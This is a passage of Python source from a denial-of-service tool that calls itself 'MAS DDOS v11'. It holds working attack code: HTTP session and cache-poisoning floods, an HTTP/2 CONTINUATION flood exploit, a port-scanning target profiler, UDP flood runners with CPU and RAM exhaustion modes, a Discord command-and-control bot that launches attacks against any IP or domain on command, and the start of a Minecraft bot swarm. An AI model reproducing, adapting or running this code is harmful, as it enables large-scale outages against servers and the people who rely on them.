                req=(b"GET "+path+b"?_="+os.urandom(8).hex().encode()+b" HTTP/1.1\r\nHost: "+hh+
                     b"\r\nUser-Agent: "+ua+b"\r\nAccept: */*\r\n"
                     b"Cookie: PHPSESSID="+fake_sess.encode()+b"; session="+fake_sess.encode()+
                     b"; _csrf="+fake_csrf.encode()+b"; auth_token="+os.urandom(32).hex().encode()+
                     b"\r\nX-CSRF-Token: "+fake_csrf.encode()+
                     b"\r\nCache-Control: no-cache,no-store\r\n"
                     b"Connection: keep-alive\r\n\r\n")
                s.sendall(req); _inc(s=1,b=len(req))
        except OSError: _inc(d=1)
        finally:
            try: s.close()
            except: pass
        n+=1
        if n>=512: _flush(); n=0
    _flush()

def _bypass_cache_poison_flood(tracker,port,stop):
    """
    Cache poisoning flood — injects conflicting Host/X-Forwarded headers to pollute CDN cache
    + hammers unique paths to overflow edge cache storage.
    """
    n=0
    FAKE_HOSTS_POISON=[b"evil.attacker.com",b"cache-poison.local",b"127.0.0.1",b"internal.server"]
    while not stop.is_set():
        try:
            s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
            s.setsockopt(socket.SOL_SOCKET,socket.SO_SNDBUF,8*1024*1024)
            s.settimeout(4.0); s.connect((tracker.ip(),port))
            hh=tracker.host_header; ua=random.choice(_FAKE_UAS_BYPASS)
            for _ in range(32):
                if stop.is_set(): break
                # unique path per request — overflows edge cache index
                unique_path=(b"/api/v"+str(random.randint(1,9)).encode()+b"/"+
                             os.urandom(8).hex().encode()+b"?v="+
                             str(random.randint(0,999999)).encode())
                poison_host=random.choice(FAKE_HOSTS_POISON)
                req=(b"GET "+unique_path+b" HTTP/1.1\r\nHost: "+hh+
                     b"\r\nUser-Agent: "+ua+b"\r\nAccept: */*\r\n"
                     b"X-Forwarded-Host: "+poison_host+b"\r\n"
                     b"X-Forwarded-For: "+f"{random.randint(1,254)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,254)}".encode()+b"\r\n"
                     b"X-Original-URL: "+unique_path+b"\r\n"
                     b"X-Rewrite-URL: "+unique_path+b"\r\n"
                     b"X-Forwarded-Proto: https\r\n"
                     b"Cache-Control: no-cache\r\n"
                     b"Pragma: no-cache\r\n"
                     b"Connection: keep-alive\r\n\r\n")
                s.sendall(req); _inc(s=1,b=len(req))
        except OSError: _inc(d=1)
        finally:
            try: s.close()
            except: pass
        n+=1
        if n>=512: _flush(); n=0
    _flush()

def _bypass_http2_continuation(tracker,port,stop):
    """
    HTTP/2 CONTINUATION frame flood (CVE-2024-27316 / 'HTTP/2 CONTINUATION Flood').
    Sends HEADERS frame with END_HEADERS=0 then infinite CONTINUATION frames.
    Many HTTP/2 servers buffer indefinitely without enforcing limits.
    """
    H2P=b"PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n"
    def h2f(ft,fl,sid,pl):
        ln=len(pl); return struct.pack("!I",(ln<<8)|ft)[1:]+struct.pack("!BI",fl,sid&0x7FFFFFFF)+pl
    def settings_f():
        return h2f(0x4,0,0,struct.pack("!HI",0x1,4096)+struct.pack("!HI",0x3,0x7FFFFFFF)+struct.pack("!HI",0x4,1<<24))
    def wupd(sid,inc): return h2f(0x8,0,sid,struct.pack("!I",inc&0x7FFFFFFF))
    def headers_no_end(sid,sni,ua):
        def hl(n,v): return b'\x00'+bytes([len(n)])+n+bytes([len(v)])+v
        hpack=(b'\x82\x87\x84'+hl(b':authority',sni.encode())+hl(b'user-agent',ua)+
               hl(b'accept',b'*/*'))
        # END_HEADERS flag = 0 — server must wait for CONTINUATION
        return h2f(0x1,0x0,sid,hpack)
    def continuation(sid,end=False):
        # random header to keep feeding — no END_HEADERS until we decide
        name=os.urandom(4).hex().encode(); val=os.urandom(16).hex().encode()
        hpack=b'\x00'+bytes([len(name)])+name+bytes([len(val)])+val
        flags=0x4 if end else 0x0
        return h2f(0x9,flags,sid,hpack)
    ctx=_byp_tls_ctx()
    try: ctx.set_alpn_protocols(["h2","http/1.1"])
    except: pass
    n=0
    while not stop.is_set():
        raw=None
        try:
            raw=socket.create_connection((tracker.ip(),port),timeout=5.0)
            sock=ctx.wrap_socket(raw,server_hostname=tracker.domain); sock.settimeout(5.0)
            ua=random.choice(_FAKE_UAS_BYPASS)
            sock.sendall(H2P+settings_f()+wupd(0,0x7FFFFFFF))
            sid=1
            for _ in range(50):   # 50 streams per connection
                if stop.is_set(): break
                sock.sendall(headers_no_end(sid,tracker.domain,ua))
                # send 200 CONTINUATION frames per stream — server buffers all
                for c in range(200):
                    if stop.is_set(): break
                    end=(c==199)
                    sock.sendall(continuation(sid,end=end))
                    _inc(s=1,b=20)
                sid+=2
                if sid>0x7FFFFFF0: sid=1
            n+=1
            if n>=32: _flush(); n=0
        except Exception: _inc(d=1)
        finally:
            if raw:
                try: raw.close()
                except: pass
    _flush()

def _bypass_server_profiler(tracker,port,stop,result_cb=None):
    """
    Target profiler — detects open ports, tech stack, WAF, response times.
    Runs once, calls result_cb(profile_dict) with findings.
    Non-destructive by itself — just observation.
    """
    import ssl as _ssl
    profile={"domain":tracker.domain,"ips":tracker.all_ips(),"open_ports":[],"stack":[],"waf":[],"avg_ms":0,"tls":False}
    # port scan
    test_ports=[80,443,8080,8443,3000,4000,5000,8000,8888,9000]
    for p in test_ports:
        if stop.is_set(): break
        try:
            s=socket.socket(socket.AF_INET,socket.SOCK_STREAM); s.settimeout(1.0)
            if s.connect_ex((tracker.ip(),p))==0: profile["open_ports"].append(p)
            s.close()
        except: pass
    # HTTP probe
    try:
        t0=time.monotonic()
        s=socket.socket(socket.AF_INET,socket.SOCK_STREAM); s.settimeout(5.0)
        s.connect((tracker.ip(),port))
        req=(b"GET / HTTP/1.1\r\nHost: "+tracker.host_header+
             b"\r\nUser-Agent: Mozilla/5.0\r\nAccept: */*\r\nConnection: close\r\n\r\n")
        s.sendall(req); resp=b""
        while True:
            chunk=s.recv(4096)
            if not chunk: break
            resp+=chunk
            if len(resp)>8192: break
        s.close()
        profile["avg_ms"]=int((time.monotonic()-t0)*1000)
        resp_str=resp.decode("utf-8","ignore").lower()
        # stack detection
        for sig,name in [("nginx","nginx"),("apache","apache"),("cloudflare","cloudflare"),
                         ("aws","aws"),("x-powered-by: php","php"),("x-powered-by: express","nodejs"),
                         ("x-aspnet","asp.net"),("server: litespeed","litespeed"),("akamai","akamai"),
                         ("x-cache","cdn-cache"),("cf-ray","cloudflare"),("x-amz","aws"),
                         ("x-vercel","vercel"),("x-netlify","netlify"),("fly-request","fly.io")]:
            if sig in resp_str: profile["stack"].append(name)
        # WAF detection
        for sig,waf in [("cloudflare","Cloudflare"),("403","possible-waf"),
                        ("429","rate-limit"),("x-sucuri","Sucuri"),("akamai","Akamai"),
                        ("incapsula","Imperva/Incapsula"),("x-datadome","DataDome"),
                        ("x-request-id","generic-waf"),("x-kong","Kong-API-GW")]:
            if sig in resp_str and waf not in profile["waf"]: profile["waf"].append(waf)
        # TLS check
        profile["tls"]=(443 in profile["open_ports"])
    except Exception as e:
        profile["error"]=str(e)
    if result_cb: result_cb(profile)
    return profile

_BYPASS_VECTORS={
    "http_flood":       _bypass_http_loop,
    "tls_flood":        _bypass_tls_loop,
    "h2_rapid_reset":   _bypass_h2_rapid_reset,
    "tls_reneg":        _bypass_tls_reneg,
    "http_pipeline":    _bypass_http_pipeline,
    "slowloris":        _bypass_slowloris,
    "rudy":             _bypass_rudy,
    "quic_flood":       _bypass_quic_flood,
    "dns_water_torture":_bypass_dns_water_torture,
    "graphql_bomb":     _bypass_graphql_bomb,
    "websocket_hold":   _bypass_websocket_hold,
    "http_range_flood": _bypass_http_range_flood,
    "multipart_slow":   _bypass_multipart_slow,
    "xml_bomb":         _bypass_xml_bomb,
    "auth_flood":       _bypass_auth_flood,
    "session_exhaust":  _bypass_session_exhaust,
    "cache_poison":     _bypass_cache_poison_flood,
    "h2_continuation":  _bypass_http2_continuation,
}

def run_bypass_domain_session(domain,port,vectors,threads_per_vector,stop_ev,
                               on_tick=None,on_done=None,resolve_interval=5.0):
    try: tracker=DomainTracker(domain,port=port,interval=resolve_interval)
    except Exception as e:
        _log(f"[BYPASS] resolve failed: {e}",RED_BRIGHT)
        if on_done: on_done()
        return
    _log(f"[BYPASS] DomainTracker→ {domain} = {tracker.all_ips()}",CYAN)
    _log(f"[BYPASS] vectors: {vectors} | {threads_per_vector}T each | {len(vectors)*threads_per_vector} total",ORANGE)
    all_threads=[]
    for vec in vectors:
        fn=_BYPASS_VECTORS.get(vec)
        if fn is None: continue
        for _ in range(threads_per_vector):
            t=threading.Thread(target=fn,args=(tracker,port,stop_ev),daemon=True)
            t.start(); all_threads.append(t)
    t0=time.monotonic()
    while not stop_ev.is_set():
        time.sleep(1.0)
        if on_tick:
            alive=sum(1 for t in all_threads if t.is_alive())
            on_tick(time.monotonic()-t0,alive)
    tracker.stop()
    if on_done: on_done()

# ══════════════════════════════════════════════════════════════════════════════
#  MULTIPROCESSING SESSION RUNNER
# ══════════════════════════════════════════════════════════════════════════════
def run_mp_session(dst_ip,port,mode,n_proc,n_threads,duration,psz,rate,
                   mc_hold,mc_conns,cpu_peg,ram_bomb,ram_pct,
                   on_tick,on_done,on_crash,
                   max_mode=False,adaptive=False):
    global _mp_sent,_mp_bytes,_mp_drop,_mp_lat_sum,_mp_lat_cnt,_mp_lat_min,_mp_lat_max
    global _active_stop_ev

    if max_mode:
        psz=MAX_PAYLOAD; cpu_peg=True; ram_bomb=True; ram_pct=100; adaptive=False
        _log("[*] ☠ MAX V10 — 100% CPU + RAM + ALL VECTORS — NO LIMITS",NUKE_COL)

    mp_s,mp_b,mp_d,mp_ls,mp_lc,mp_lmin,mp_lmax=_new_mp_counters()
    _mp_sent=mp_s;_mp_bytes=mp_b;_mp_drop=mp_d
    _mp_lat_sum=mp_ls;_mp_lat_cnt=mp_lc;_mp_lat_min=mp_lmin;_mp_lat_max=mp_lmax

    stop_ev=multiprocessing.Event(); _active_stop_ev=stop_ev
    t0=time.monotonic(); cores=os.cpu_count() or 4
    kwargs={"psz":psz,"rate":rate,"mc_hold":mc_hold,"mc_conns":mc_conns}

    if mode in _COMBOS:    modes_list=_COMBOS[mode]
    elif mode in _WORKER_MAP: modes_list=[mode]
    else:                     modes_list=["udp"]

    mp_args=(mp_s,mp_b,mp_d,mp_ls,mp_lc,mp_lmin,mp_lmax)

    procs=[]
    chunk_sz=max(1,len(modes_list)//max(n_proc,1)+1)
    for i in range(0,len(modes_list),chunk_sz):
        chunk=modes_list[i:i+chunk_sz]
        p=multiprocessing.Process(target=_proc_entry,
            args=(chunk,dst_ip,port,n_threads,kwargs,stop_ev,*mp_args),daemon=True)
        p.start(); procs.append(p)
        _bot_up()

    governor=None
    if adaptive:
        governor=Governor(modes_list,dst_ip,port,n_threads,kwargs,stop_ev,mp_args)
        governor.start()
        _log(f"[GOV] adaptive governor armed — target {GOV_CPU_TARGET}% CPU",CYAN)

    cpu_procs=[]
    if cpu_peg:
        for _ in range(cores):
            cp=multiprocessing.Process(target=_cpu_burn_w,args=(stop_ev,),daemon=True)
            cp.start(); cpu_procs.append(cp)
        _log(f"[*] CPU peg — {cores} cores burning",NUKE_COL)

    ram_procs=[]
    if ram_bomb:
        rp=multiprocessing.Process(target=_ram_bomb_w,args=(stop_ev,ram_pct),daemon=True)
        rp.start(); ram_procs.append(rp)
        _log(f"[*] RAM bomb armed — target {ram_pct}%",NUKE_COL)

    deadline=(t0+duration) if duration>0 else None
    pp=pb=0; pt=t0

    while not stop_ev.is_set():
        nxt=t0+int(time.monotonic()-t0)+1.0; w=nxt-time.monotonic()
        if w>0: stop_ev.wait(w)
        if stop_ev.is_set(): break
        now=time.monotonic(); el=now-t0; dt=max(now-pt,0.001)
        sent,byt,drop,lmin,lmax,lc,ls=_snap_mp()
        pps=(sent-pp)/dt; mbps=((byt-pb)*8/dt)/1e6
        avg_lat=(ls/lc/1000.0) if lc>0 else 0.0
        bots=len([p for p in procs if p.is_alive()])
        on_tick(el,sent,byt,drop,pps,mbps,avg_lat,0.0,0.0,0,bots)
        col=NUKE_COL if(max_mode or ram_bomb) else _MODE_COLORS.get(mode,CYAN)
        _log(f"[{el:5.1f}s][{mode.upper()}] pkts:{sent:>10,} | pps:{pps:>9,.0f} | {mbps:>7.2f} Mbps | procs:{bots}",col)
        pp=sent;pb=byt;pt=now
        if deadline and now>=deadline: stop_ev.set()

    stop_ev.set()
    if governor: governor.stop()
    for p in procs:
        try: p.join(timeout=1.5); (p.kill() if p.is_alive() else None)
        except: pass
        _bot_dn()
    for p in cpu_procs:
        try: p.join(timeout=0.5); (p.kill() if p.is_alive() else None)
        except: pass
    for p in ram_procs:
        try: p.join(timeout=0.5); (p.kill() if p.is_alive() else None)
        except: pass

    el=time.monotonic()-t0
    sent,byt,drop,*_=_snap_mp()
    ap=sent/el if el>0 else 0; am=(byt*8/el)/1e6 if el>0 else 0
    _log("",WHITE); _log(f"[+] total: {sent:,} | {byt/1048576:.2f} MB | avg {ap:,.0f} pps | {am:.2f} Mbps",GREEN_BRIGHT)
    _log(f"    drops: {drop:,} | elapsed: {el:.1f}s",GREEN); _log("",WHITE)
    on_done()

# ══════════════════════════════════════════════════════════════════════════════
#  THREAD-ONLY SESSION (intensity modes)
# ══════════════════════════════════════════════════════════════════════════════
def _udp_hot(ip,port,v,psz,pace_ms,stop_ev,pkt_limit=0):
    tid=_alloc_tid(); fam=socket.AF_INET if v==4 else socket.AF_INET6; dst=_dest(ip,port,v)
    socks=[]
    for _ in range(SOCK_POOL_N):
        s=_make_sock(fam,socket.SOCK_DGRAM); s.setblocking(False)
        try: s.connect(dst)
        except OSError: pass
        socks.append(s)
    pool,pmask=_rand_pool(psz); smask=SOCK_POOL_N-1; delay=pace_ms/1000.0
    idx=0; sidx=0; n=0; total=0; ls=0; lb=0; ld=0
    try:
        while not stop_ev.is_set():
            try: socks[sidx&smask].send(pool[idx&pmask]); ls+=1; lb+=psz
            except BlockingIOError: pass
            except OSError: ld+=1
            idx+=1; sidx+=1; n+=1; total+=1
            if delay: time.sleep(delay)
            if n>=BURST_FLUSH:
                _tl_sent[tid]+=ls; _tl_bytes[tid]+=lb; _tl_drop[tid]+=ld
                ls=lb=ld=0; n=0
            if pkt_limit and total>=pkt_limit: stop_ev.set(); break
    finally:
        _tl_sent[tid]+=ls; _tl_bytes[tid]+=lb; _tl_drop[tid]+=ld
        for s in socks:
            try: s.close()
            except: pass

def _udp_amp_hot(ip,port,v,pace_ms,stop_ev,pkt_limit=0):
    tid=_alloc_tid(); fam=socket.AF_INET if v==4 else socket.AF_INET6; dst=_dest(ip,port,v)
    s=_make_sock(fam,socket.SOCK_DGRAM); s.setblocking(False)
    try: s.connect(dst)
    except OSError: pass
    pool,pmask=_rand_pool(MAX_PAYLOAD); delay=pace_ms/1000.0
    idx=0; n=0; total=0; ls=0; lb=0; ld=0
    try:
        while not stop_ev.is_set():
            try: s.send(pool[idx&pmask]); ls+=1; lb+=MAX_PAYLOAD
            except BlockingIOError: pass
            except OSError: ld+=1
            idx+=1; n+=1; total+=1
            if delay: time.sleep(delay)
            if n>=BURST_FLUSH:
                _tl_sent[tid]+=ls; _tl_bytes[tid]+=lb; _tl_drop[tid]+=ld
                ls=lb=ld=0; n=0
            if pkt_limit and total>=pkt_limit: stop_ev.set(); break
    finally:
        _tl_sent[tid]+=ls; _tl_bytes[tid]+=lb; _tl_drop[tid]+=ld
        try: s.close()
        except: pass

def _cpu_burn_thr(stop_ev):
    while not stop_ev.is_set():
        x=1
        for i in range(500_000): x=(x*6364136223846793005+1442695040888963407)%(2**64); x^=i

def _ram_bomb_thr(stop_ev,target_pct=99):
    slabs=[]; slab_sz=256*1024*1024
    def _pct():
        try:
            if _PSUTIL: return psutil.virtual_memory().percent
        except: pass
        try:
            info={}
            for ln in open("/proc/meminfo"):
                k,v=ln.split(":",1); info[k.strip()]=int(v.split()[0])
            t=info.get("MemTotal",1); a=info.get("MemAvailable",t)
            return (t-a)/t*100.0
        except: return 0.0
    while not stop_ev.is_set():
        if _pct()>=target_pct: stop_ev.wait(2.0); continue
        try:
            slab=bytearray(slab_sz)
            for off in range(0,slab_sz,4096): memoryview(slab)[off]=0xFF
            slabs.append(slab)
        except MemoryError: stop_ev.wait(5.0)
        except: break
    del slabs

def run_thr_session(ip,port,workers,psz,dur,pace_ms,pkt_limit,
                    intensity_mode,on_tick,on_done,on_crash,
                    proto="udp",on_overheat=None,ram_target_pct=99):
    global _active_stop_ev
    _reset_tl()
    stop_ev=threading.Event(); _active_stop_ev=stop_ev
    try: v,_=_parse_v(ip)
    except Exception as e: _log(f"[!] {e}",RED_BRIGHT); on_done(); return
    t0=time.monotonic(); cores=os.cpu_count() or 4; thr_list=[]

    def go(fn,*args):
        def _w():
            _bot_up()
            try: fn(*args)
            finally: _bot_dn()
        t=threading.Thread(target=_w,daemon=True); t.start(); thr_list.append(t)

    actual_w=workers
    if intensity_mode=="low":
        actual_w=8
        for _ in range(actual_w): go(_udp_hot,ip,port,v,512,20,stop_ev,0)
        deadline=t0+30; _log(f"[*] LOW — 8 bots | 20ms | 512B | 30s",MODE_COL)
    elif intensity_mode=="medium":
        actual_w=32
        for _ in range(actual_w): go(_udp_hot,ip,port,v,1400,5,stop_ev,0)
        deadline=t0+MAX_DURATION; _log(f"[*] MEDIUM — 32 bots | 5ms | 1400B | ∞",MODE_COL)
    elif intensity_mode=="high":
        actual_w=128; half=actual_w//2
        for _ in range(half): go(_udp_hot,ip,port,v,1400,0,stop_ev,0)
        for _ in range(actual_w-half): go(_udp_amp_hot,ip,port,v,0,stop_ev,0)
        deadline=t0+MAX_DURATION; _log(f"[*] HIGH — 128 bots | 0ms | ∞",ORANGE)
    elif intensity_mode=="max":
        actual_w=max(workers,cores*16); half=actual_w//2
        for _ in range(half): go(_udp_hot,ip,port,v,MAX_PAYLOAD,0,stop_ev,0)
        for _ in range(actual_w-half): go(_udp_amp_hot,ip,port,v,0,stop_ev,0)
        for _ in range(cores): threading.Thread(target=_cpu_burn_thr,args=(stop_ev,),daemon=True).start()
        deadline=t0+MAX_DURATION; _log(f"[*] MAX — {actual_w} bots | MAX payload | {cores} cores | ∞",RED_BRIGHT)
    elif intensity_mode=="ultramax":
        actual_w=max(workers,cores*24); half=actual_w//2
        for _ in range(half): go(_udp_hot,ip,port,v,MAX_PAYLOAD,0,stop_ev,0)
        for _ in range(actual_w-half): go(_udp_amp_hot,ip,port,v,0,stop_ev,0)
        for _ in range(cores): threading.Thread(target=_cpu_burn_thr,args=(stop_ev,),daemon=True).start()
        threading.Thread(target=_ram_bomb_thr,args=(stop_ev,99),daemon=True).start()
        deadline=t0+MAX_DURATION; _log(f"[*] ULTRAMAX — {actual_w} bots | MAX payload | {cores} cores | RAM bomb | ∞",ULTRA_COL)
    elif intensity_mode=="ultramax_plus":
        actual_w=max(workers,cores*32); half=actual_w//2
        for _ in range(half): go(_udp_hot,ip,port,v,MAX_PAYLOAD,0,stop_ev,0)
        for _ in range(actual_w-half): go(_udp_amp_hot,ip,port,v,0,stop_ev,0)
        for _ in range(cores*2): threading.Thread(target=_cpu_burn_thr,args=(stop_ev,),daemon=True).start()
        threading.Thread(target=_ram_bomb_thr,args=(stop_ev,100),daemon=True).start()
        deadline=t0+MAX_DURATION; _log(f"[*] ULTRAMAX+ — {actual_w} bots | absolute ceiling | ∞",ULTRAPLUS_COL)
    else:
        actual_w=16
        for _ in range(actual_w): go(_udp_hot,ip,port,v,1400,0,stop_ev,0)
        deadline=t0+MAX_DURATION

    pp=pb=0; pt=t0
    while not stop_ev.is_set():
        nxt=t0+int(time.monotonic()-t0)+1.0; w=nxt-time.monotonic()
        if w>0: stop_ev.wait(w)
        if stop_ev.is_set(): break
        now=time.monotonic(); el=now-t0; dt=max(now-pt,0.001)
        s,b,d,ls,lc,lmin,lmax=_snap_tl()
        pps=(s-pp)/dt; mbps=((b-pb)*8/dt)/1e6
        avg_lat=(ls/lc/1000.0) if lc>0 else 0.0
        bots=_bots()
        on_tick(el,s,b,d,pps,mbps,avg_lat,0.0,0.0,0,bots)
        pp=s;pb=b;pt=now
        if deadline and now>=deadline: stop_ev.set()
    stop_ev.set()
    on_done()

# ══════════════════════════════════════════════════════════════════════════════
#  DISCORD C2  (unchanged from v10)
# ══════════════════════════════════════════════════════════════════════════════
_bot_active=False; _bot_session_lck=threading.Lock()

def _start_discord_bot():
    try:
        import discord
    except ImportError:
        _log("[C2] discord.py not installed — pip install discord.py",RED_BRIGHT); return
    intents=discord.Intents.default(); intents.message_content=True
    client=discord.Client(intents=intents)
    pfx=BOT_CONFIG["prefix"]; auth=BOT_CONFIG["auth_ids"]; ch_id=BOT_CONFIG["channel_id"]

    @client.event
    async def on_ready():
        _log(f"[C2] Discord bot online as {client.user}",GREEN_BRIGHT)

    @client.event
    async def on_message(msg):
        global _bot_active
        if msg.author.id not in auth: return
        if ch_id and msg.channel.id!=ch_id: return
        if not msg.content.startswith(pfx): return
        parts=msg.content[len(pfx):].split(); cmd=parts[0].lower() if parts else ""
        if cmd=="status":
            with _bot_session_lck:
                active=_bot_active
            prox=PROXY_MGR.enabled_proxies()
            live=sum(1 for p in prox if p.status=="LIVE")
            await msg.channel.send(f"{'🟢 Session RUNNING' if active else '🔴 Idle'}\nProxies: {len(prox)} enabled / {live} live")
            return
        if cmd=="stop":
            _request_stop()
            with _bot_session_lck: _bot_active=False
            await msg.channel.send("🔴 Session stopped."); return
        if cmd in("flood","attack"):
            with _bot_session_lck:
                if _bot_active: await msg.channel.send("⚠️ Session running — `!stop` first."); return
                if len(parts)<3: await msg.channel.send(f"Usage: `{pfx}flood <ip/domain> <port> [mode] [procs] [threads] [secs]`"); return
                try:
                    target=parts[1]; port=int(parts[2])
                    mode=parts[3].lower() if len(parts)>3 else "both"
                    n_proc=int(parts[4]) if len(parts)>4 else max(2,(os.cpu_count()or 4)//2)
                    n_thr=int(parts[5]) if len(parts)>5 else 8
                    dur=int(parts[6]) if len(parts)>6 else 60
                    ip=resolve_domain(target)
                except Exception as e: await msg.channel.send(f"❌ Bad args: {e}"); return
                _bot_active=True; _request_stop()
                max_mode=(mode=="max_v10")
                def _done():
                    global _bot_active
                    with _bot_session_lck: _bot_active=False
                threading.Thread(target=run_mp_session,
                    args=(ip,port,mode,n_proc,n_thr,dur,MAX_PAYLOAD,0,500,200,
                          max_mode,max_mode,99,lambda*a:None,_done,lambda*a:None),
                    kwargs={"max_mode":max_mode},daemon=True).start()
                label="MAX V10 ☠" if max_mode else mode.upper()
                await msg.channel.send(
                    f"🟢 **{label}** → `{target}` (`{ip}`):{port} | {n_proc}P×{n_thr}T | {dur}s\n"
                    f"Use `!status` · `!stop` · `!modes` to control.")
            return
        if cmd=="maxv10":
            with _bot_session_lck:
                if _bot_active: await msg.channel.send("⚠️ Running — `!stop` first."); return
                if len(parts)<3: await msg.channel.send(f"Usage: `{pfx}maxv10 <ip/domain> <port>`"); return
                try: target=parts[1]; port=int(parts[2]); ip=resolve_domain(target)
                except Exception as e: await msg.channel.send(f"❌ {e}"); return
                _bot_active=True; _request_stop()
                def _done():
                    global _bot_active
                    with _bot_session_lck: _bot_active=False
                threading.Thread(target=run_mp_session,
                    args=(ip,port,"max_v10",os.cpu_count() or 4,16,0,MAX_PAYLOAD,0,500,200,
                          True,True,100,lambda*a:None,_done,lambda*a:None),
                    kwargs={"max_mode":True},daemon=True).start()
                await msg.channel.send(f"☠ **MAX V10** → `{target}` (`{ip}`):{port} | ALL VECTORS | ∞")
            return
        help_txt=(f"**MAS DDOS v11 Bot Commands**\n"
                  f"`{pfx}flood <ip/domain> <port> [mode] [procs] [threads] [secs]`\n"
                  f"`{pfx}maxv10 <ip/domain> <port>` — MAX V10 ☠\n"
                  f"`{pfx}stop` — stop session\n`{pfx}status` — live stats + proxy info\n`{pfx}modes` — all mode names")
        await msg.channel.send(help_txt)
    client.run(BOT_CONFIG["token"])


# ══════════════════════════════════════════════════════════════════════════════
#  GRADIENT HEADER HELPER
# ══════════════════════════════════════════════════════════════════════════════
def _draw_gradient_h(canvas,x0,y0,x1,y1,c_left,c_right,steps=60):
    try:
        r0,g0,b0=canvas.winfo_rgb(c_left); r1,g1,b1=canvas.winfo_rgb(c_right)
        r0,g0,b0=r0>>8,g0>>8,b0>>8; r1,g1,b1=r1>>8,g1>>8,b1>>8
        w=max(1,x1-x0); sw=max(1,w//steps)
        for i in range(steps):
            t=i/(steps-1) if steps>1 else 0
            r=int(r0+(r1-r0)*t); g=int(g0+(g1-g0)*t); b=int(b0+(b1-b0)*t)
            col=f"#{r:02x}{g:02x}{b:02x}"
            sx=x0+i*sw; ex=min(x0+(i+1)*sw+1,x1)
            canvas.create_rectangle(sx,y0,ex,y1,fill=col,outline="")
    except Exception: pass


# ══════════════════════════════════════════════════════════════════════════════
#  GUI  —  MAS VOID v11  PROXY BEAST
# ══════════════════════════════════════════════════════════════════════════════
#  MC BOT SWARM ENGINE  v14 — WAVE BURST | BOTS/SEC | CHAT SPAM | SKIN WASTE
# ══════════════════════════════════════════════════════════════════════════════
class MCBotSwarm:
    """
    v14 MC Bot Swarm — Wave bursts, bots/sec tracking, chat spam,
    version cycling, skin waste, reconnect storm, unlimited bot count.
    """
    from collections import deque as _deque

    def __init__(self):
        self._lock        = threading.Lock()
        # counters
        self.connected    = 0
        self.total_joins  = 0
        self.total_kicks  = 0
        self.total_udp    = 0
        self.total_syn    = 0
        self.total_fails  = 0
        self.total_chat   = 0
        # bots/sec — rolling 1-second window using timestamps
        self._join_times  = MCBotSwarm._deque()
        self._bps_lock    = threading.Lock()
        # config
        self._log_cb      = None
        self._stop        = threading.Event()
        self._threads: list[threading.Thread] = []
        # options (set via start())
        self._chat_spam   = False
        self._chat_text   = ""
        self._skin_waste  = False
        self._ver_cycle   = False
        self._storm_mode  = False   # on kick: instant re-queue instead of sleep
        self._name_pool: list = []  # custom name pool from file
        self._ver_idx     = 0       # for cycling through _MC_PROTOS in order

    # ── public ────────────────────────────────────────────────────────────────
    def start(self, host, port, n_bots, hold_ms, udp_threads, syn_threads,
              wave_size=0, wave_interval_ms=0,
              chat_spam=False, chat_text="",
              skin_waste=False, ver_cycle=False, storm_mode=False,
              name_pool: list | None = None,
              log_cb=None):
        self._stop.clear()
        with self._lock:
            self.connected=0; self.total_joins=0; self.total_kicks=0
            self.total_udp=0; self.total_syn=0; self.total_fails=0
            self.total_chat=0
        with self._bps_lock:
            self._join_times.clear()
        self._log_cb     = log_cb
        self._host       = host
        self._port       = port
        self._chat_spam  = chat_spam
        self._chat_text  = chat_text or random.choice(_MC_CHAT_MSGS)
        self._skin_waste = skin_waste
        self._ver_cycle  = ver_cycle
        self._storm_mode = storm_mode
        self._name_pool  = list(name_pool) if name_pool else []
        self._ver_idx    = 0

        try: self._ip = socket.gethostbyname(host)
        except Exception as e:
            if log_cb: log_cb(f"[MC] resolve failed: {e}", RED_BRIGHT); return

        # wave launcher vs flat launch
        if wave_size > 0 and n_bots > wave_size:
            t = threading.Thread(target=self._wave_launcher,
                                 args=(n_bots, hold_ms, wave_size, wave_interval_ms),
                                 daemon=True)
            t.start(); self._threads.append(t)
        else:
            for i in range(n_bots):
                t = threading.Thread(target=self._bot_loop,
                                     args=(i, hold_ms), daemon=True)
                t.start(); self._threads.append(t)

        for _ in range(udp_threads):
            t = threading.Thread(target=self._udp_loop, daemon=True)
            t.start(); self._threads.append(t)

        for _ in range(syn_threads):
            t = threading.Thread(target=self._syn_loop, daemon=True)
            t.start(); self._threads.append(t)

        mode_flags = []
        if chat_spam:  mode_flags.append("CHAT")
        if skin_waste: mode_flags.append("SKIN")
        if ver_cycle:  mode_flags.append("VER-CYCLE")
        if storm_mode: mode_flags.append("STORM")
        flags_str = " | ".join(mode_flags) if mode_flags else "standard"

        if log_cb:
            log_cb(f"[MC] ⛏ swarm v14 → {host}:{port}", PROXY_ON)
            log_cb(f"[MC] {n_bots} bots | wave={wave_size or 'flat'} | "
                   f"wint={wave_interval_ms}ms | {flags_str}", CYAN)
            log_cb(f"[MC] UDP={udp_threads} SYN={syn_threads} | "
                   f"name_pool={len(self._name_pool)}", MC_GREEN)

    def stop(self):
        self._stop.set()

    def bots_per_sec(self) -> int:
        """Count joins in the last 1 second."""
        now = time.monotonic()
        cutoff = now - 1.0
        with self._bps_lock:
            while self._join_times and self._join_times[0] < cutoff:
                self._join_times.popleft()
            return len(self._join_times)

    def snapshot(self):
        with self._lock:
            return (self.connected, self.total_joins, self.total_kicks,
                    self.total_udp, self.total_syn, self.total_fails,
                    self.total_chat)

    def _record_join(self):
        with self._bps_lock:
            self._join_times.append(time.monotonic())

    def _next_proto(self) -> int:
        if self._ver_cycle:
            with self._lock:
                p = _MC_PROTOS[self._ver_idx % len(_MC_PROTOS)]
                self._ver_idx += 1
            return p
        return random.choice(_MC_PROTOS)

    # ── wave launcher ─────────────────────────────────────────────────────────
    def _wave_launcher(self, total, hold_ms, wave_size, wave_interval_ms):
        interval = wave_interval_ms / 1000.0
        spawned  = 0
        wave_num = 0
        while spawned < total and not self._stop.is_set():
            batch = min(wave_size, total - spawned)
            wave_num += 1
            if self._log_cb:
                self._log_cb(
                    f"[MC] 🌊 WAVE {wave_num} → {batch} bots "
                    f"({spawned+batch}/{total} total)", ORANGE)
            for i in range(batch):
                t = threading.Thread(target=self._bot_loop,
                                     args=(spawned + i, hold_ms), daemon=True)
                t.start(); self._threads.append(t)
            spawned += batch
            if spawned < total and interval > 0:
                self._stop.wait(interval)

    # ── bot loop ──────────────────────────────────────────────────────────────
    def _bot_loop(self, idx, hold_ms):
        hold_s  = hold_ms / 1000.0
        attempt = 0

        while not self._stop.is_set():
            attempt += 1
            name  = _mc_rand_name(self._name_pool if self._name_pool else None)
